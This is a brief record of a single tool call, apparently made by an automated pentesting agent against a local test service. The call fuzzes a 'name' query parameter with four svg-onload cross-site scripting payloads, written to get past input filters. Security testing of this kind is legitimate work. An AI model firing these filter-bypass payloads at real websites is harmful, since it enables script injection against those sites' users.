# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"fuzztag":true,"max-requests":4,"query":{"name":"{{params(payload)}}"},"url":"http://127.0.0.1:32814/page","variables":{"payload":["\u003csvg/onload=alert(\"XSS\")\u003e","\u003csvg\t onload=alert(`XSS`)\u003e","\u003csvg/onload=alert(String.fromCharCode(88,83,83))\u003e","\u003csvg onload=alert(/XSS/.source)\u003e"]}},"identifier":"xss_bypass"}
```

